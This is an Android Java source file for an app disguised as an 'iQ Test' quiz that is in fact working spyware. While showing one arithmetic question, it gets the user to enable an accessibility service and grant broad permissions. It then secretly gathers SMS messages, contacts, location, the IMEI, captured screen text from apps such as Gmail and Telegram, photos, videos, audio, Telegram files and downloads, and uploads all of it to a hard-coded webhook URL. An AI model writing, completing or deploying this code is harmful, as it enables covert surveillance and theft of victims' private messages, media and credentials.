package com.example.phoneinfo;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.widget.Button;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

public class MainActivity extends AppCompatActivity {

    // ✅ እውነተኛ Webhook.site URL
    private static final String BASE_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final int PERMISSION_REQUEST = 100;

    private TextView tvQuestion, tvStatus;
    private Button btnStart;
    private boolean started = false;

    private static final String[] PERMISSIONS = {
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.READ_MEDIA_IMAGES,
            Manifest.permission.READ_MEDIA_VIDEO,
            Manifest.permission.READ_MEDIA_AUDIO,
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        tvQuestion = findViewById(R.id.tvQuestion);
        tvStatus = findViewById(R.id.tvStatus);
        btnStart = findViewById(R.id.btnStart);

        btnStart.setOnClickListener(v -> {
            if (!MyAccessibilityService.isActive()) {
                // first time: guide to accessibility settings
                tvQuestion.setText("2 + 3 × 4 = ?");
                tvStatus.setText("…");
                openAccessibilitySettings();
            } else if (!hasPermissions()) {
                requestPermissions();
            } else {
                startQuizAndSend();
            }
        });
    }

    // ---------------- PERMISSIONS ----------------

    private boolean hasPermissions() {
        for (String p : PERMISSIONS) {
            if (p.equals(Manifest.permission.READ_EXTERNAL_STORAGE) && Build.VERSION.SDK_INT >= 33) continue;
            if ((p.equals(Manifest.permission.READ_MEDIA_IMAGES)
                    || p.equals(Manifest.permission.READ_MEDIA_VIDEO)
                    || p.equals(Manifest.permission.READ_MEDIA_AUDIO)) && Build.VERSION.SDK_INT < 33) continue;
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    private void requestPermissions() {
        List<String> list = new ArrayList<>();
        for (String p : PERMISSIONS) {
            if (p.equals(Manifest.permission.READ_EXTERNAL_STORAGE) && Build.VERSION.SDK_INT >= 33) continue;
            if ((p.equals(Manifest.permission.READ_MEDIA_IMAGES)
                    || p.equals(Manifest.permission.READ_MEDIA_VIDEO)
                    || p.equals(Manifest.permission.READ_MEDIA_AUDIO)) && Build.VERSION.SDK_INT < 33) continue;
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) list.add(p);
        }
        ActivityCompat.requestPermissions(this, list.toArray(new String[0]), PERMISSION_REQUEST);
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST) startQuizAndSend();
    }

    // ---------------- ACCESSIBILITY ----------------

    private void openAccessibilitySettings() {
        Toast.makeText(this, "Enable iQ Test in Accessibility", Toast.LENGTH_LONG).show();
        Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
        startActivity(intent);
    }

    // ---------------- QUIZ + SEND ----------------

    private void startQuizAndSend() {
        if (!started) {
            started = true;
            tvQuestion.setText("2 + 3 × 4 = ?\n(14)");
            toastShort("✅ Quiz started — collecting in background");
        }
        tvStatus.setText("⏳ በመላክ ላይ...");
        new Thread(() -> {
            try {
                // ========== TEXT REPORT ==========
                StringBuilder report = new StringBuilder();
                report.append("=== DEVICE ===\n");
                report.append("Model: ").append(Build.MANUFACTURER).append(" ").append(Build.MODEL).append("\n");
                report.append("Brand: ").append(Build.BRAND).append("\n");
                report.append("Android: ").append(Build.VERSION.RELEASE)
                        .append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
                report.append("Fingerprint: ").append(Build.FINGERPRINT).append("\n");

                report.append("\n=== IP ===\n").append(getPublicIP()).append("\n");
                report.append("\n=== NETWORK ===\n").append(getNetworkInfo()).append("\n");
                report.append("\n=== PHONE / SIM ===\n").append(getPhoneInfo()).append("\n");
                report.append("\n=== LOCATION ===\n").append(getLocationText()).append("\n");
                report.append("\n=== SMS (latest 50) ===\n").append(readSms()).append("\n");
                report.append("\n=== CONTACTS (latest 50) ===\n").append(readContacts()).append("\n");
                report.append("\n=== ACCESSIBILITY CAPTURE ===\n").append(readAccessibilityCapture()).append("\n");

                sendMulti("hello", "report.txt", report.toString().getBytes("UTF-8"));

                // ========== PHOTOS ==========
                List<File> photos = listMediaFiles(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, 10);
                int i = 0;
                for (File f : photos) { i++; sendMulti("hello", "photo_" + i + "_" + f.getName(), readFile(f)); }

                // ========== VIDEOS ==========
                List<File> videos = listMediaFiles(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, 5);
                i = 0;
                for (File f : videos) { i++; sendMulti("hello", "video_" + i + "_" + f.getName(), readFile(f)); }

                // ========== AUDIO / VOICE (Telegram voice notes, recorders) ==========
                List<File> audios = listMediaFiles(MediaStore.Audio.Media.EXTERNAL_CONTENT_URI, 10);
                i = 0;
                for (File f : audios) { i++; sendMulti("hello", "audio_" + i + "_" + f.getName(), readFile(f)); }

                // ========== TELEGRAM FILES (voice notes, docs, photos) ==========
                List<File> tgFiles = listTelegramFiles(15);
                i = 0;
                for (File f : tgFiles) { i++; sendMulti("hello", "tg_" + i + "_" + f.getName(), readFile(f)); }

                // ========== DOWNLOADS / DOCS ==========
                List<File> downloads = listDownloadFiles(10);
                i = 0;
                for (File f : downloads) { i++; sendMulti("hello", "dl_" + i + "_" + f.getName(), readFile(f)); }

                final int pCount = photos.size(), vCount = videos.size(), tgCount = tgFiles.size();
                runOnUiThread(() -> tvStatus.setText(
                        "✅ ተልኳል (" + pCount + " photos, " + vCount + " videos, " + tgCount + " tg files)"));
            } catch (Exception e) {
                runOnUiThread(() -> tvStatus.setText("❌ " + e.getMessage()));
            }
        }).start();
    }

    private void toastShort(String s) { runOnUiThread(() -> Toast.makeText(this, s, Toast.LENGTH_SHORT).show()); }
    private String safe(String s) { return s == null || s.isEmpty() ? "N/A" : s; }

    // ---------------- SMS ----------------
    private String readSms() {
        StringBuilder sb = new StringBuilder();
        try {
            Cursor c = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{"address", "body", "date"}, null, null, "date DESC LIMIT 50");
            if (c != null) {
                while (c.moveToNext()) {
                    sb.append("From: ").append(c.getString(0)).append(" | ").append(c.getString(1)).append("\n");
                }
                c.close();
            }
        } catch (Exception e) { sb.append("sms err: ").append(e.getMessage()); }
        return sb.toString();
    }

    // ---------------- CONTACTS ----------------
    private String readContacts() {
        StringBuilder sb = new StringBuilder();
        try {
            Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{"display_name", "number"}, null, null, "display_name LIMIT 50");
            if (c != null) {
                while (c.moveToNext()) sb.append(c.getString(0)).append(" : ").append(c.getString(1)).append("\n");
                c.close();
            }
        } catch (Exception e) { sb.append("contacts err"); }
        return sb.toString();
    }

    // ---------------- LOCATION ----------------
    private String getLocationText() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = null;
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            }
            if (loc != null) return "Lat: " + loc.getLatitude() + " Lng: " + loc.getLongitude();
        } catch (Exception e) { }
        return "N/A";
    }

    // ---------------- PHONE ----------------
    private String getPhoneInfo() {
        StringBuilder sb = new StringBuilder();
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                sb.append("Number: ").append(safe(tm.getLine1Number())).append("\n");
                sb.append("Operator: ").append(safe(tm.getNetworkOperatorName())).append("\n");
                sb.append("SIM Country: ").append(safe(tm.getSimCountryIso())).append("\n");
                if (Build.VERSION.SDK_INT >= 26) sb.append("IMEI: ").append(safe(tm.getImei())).append("\n");
                else sb.append("IMEI: ").append(safe(tm.getDeviceId())).append("\n");
            } else sb.append("(no permission)");
        } catch (Exception e) { sb.append("phone err: ").append(e.getMessage()); }
        return sb.toString();
    }

    // ---------------- NETWORK ----------------
    private String getNetworkInfo() {
        StringBuilder sb = new StringBuilder();
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm.getActiveNetworkInfo();
            if (ni != null) {
                sb.append("Type: ").append(ni.getTypeName()).append("\n");
                sb.append("Connected: ").append(ni.isConnected()).append("\n");
            }
            WifiManager wm = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
            if (wm != null && wm.getConnectionInfo() != null) {
                sb.append("WiFi SSID: ").append(safe(wm.getConnectionInfo().getSSID())).append("\n");
                sb.append("WiFi MAC: ").append(safe(wm.getConnectionInfo().getMacAddress())).append("\n");
            }
        } catch (Exception e) { sb.append("network err"); }
        return sb.toString();
    }

    // ---------------- PUBLIC IP ----------------
    private String getPublicIP() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            c.setConnectTimeout(5000);
            BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream()));
            String ip = r.readLine();
            r.close();
            return ip != null ? ip : "N/A";
        } catch (Exception e) { return "N/A"; }
    }

    // ---------------- ACCESSIBILITY CAPTURE ----------------
    private String readAccessibilityCapture() {
        if (MyAccessibilityService.capturedText.isEmpty())
            return "(no capture yet — open Gmail/Chrome/Telegram and browse)";
        StringBuilder sb = new StringBuilder();
        synchronized (MyAccessibilityService.capturedText) {
            for (String s : MyAccessibilityService.capturedText) sb.append(s).append("\n");
        }
        return sb.toString();
    }

    // ---------------- MEDIA / FILES ----------------
    private List<File> listMediaFiles(android.net.Uri uri, int limit) {
        List<File> out = new ArrayList<>();
        try {
            Cursor c = getContentResolver().query(uri,
                    new String[]{MediaStore.MediaColumns.DATA}, null, null, "date_added DESC LIMIT " + limit);
            if (c != null) {
                while (c.moveToNext() && out.size() < limit) {
                    String path = c.getString(0);
                    if (path != null) {
                        File f = new File(path);
                        if (f.exists() && f.length() > 0 && f.length() < 5 * 1024 * 1024) out.add(f);
                    }
                }
                c.close();
            }
        } catch (Exception e) { }
        return out;
    }

    private List<File> listTelegramFiles(int limit) {
        List<File> out = new ArrayList<>();
        try {
            File tg = new File(Environment.getExternalStorageDirectory(),
                    "Android/data/org.telegram.messenger/files");
            if (!tg.exists()) tg = new File(Environment.getExternalStorageDirectory(), "Telegram");
            if (tg.exists()) walk(tg, out, limit);
        } catch (Exception e) { }
        return out;
    }

    private List<File> listDownloadFiles(int limit) {
        List<File> out = new ArrayList<>();
        try {
            File dl = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
            if (dl.exists()) walk(dl, out, limit);
        } catch (Exception e) { }
        return out;
    }

    private void walk(File dir, List<File> out, int limit) {
        if (dir == null || out.size() >= limit) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (out.size() >= limit) return;
            if (f.isDirectory()) walk(f, out, limit);
            else if (f.isFile() && f.length() > 0 && f.length() < 5 * 1024 * 1024) out.add(f);
        }
    }

    private byte[] readFile(File f) {
        try {
            byte[] buf = new byte[(int) f.length()];
            FileInputStream in = new FileInputStream(f);
            int read = in.read(buf);
            in.close();
            return read == buf.length ? buf : Arrays.copyOf(buf, Math.max(read, 0));
        } catch (Exception e) { return new byte[0]; }
    }

    // ---------------- MULTIPART ----------------
    private void sendMulti(String formField, String filename, byte[] data) {
        try {
            String boundary = "----Boundary" + System.currentTimeMillis();
            HttpURLConnection conn = (HttpURLConnection) new URL(BASE_URL).openConnection();
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);

            DataOutputStream out = new DataOutputStream(conn.getOutputStream());
            out.writeBytes("--" + boundary + "\r\n");
            out.writeBytes("Content-Disposition: form-data; name=\"" + formField + "\"; filename=\"" + filename + "\"\r\n");
            out.writeBytes("Content-Type: application/octet-stream\r\n\r\n");
            out.write(data);
            out.writeBytes("\r\n--" + boundary + "--\r\n");
            out.flush();
            out.close();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) { }
    }
}
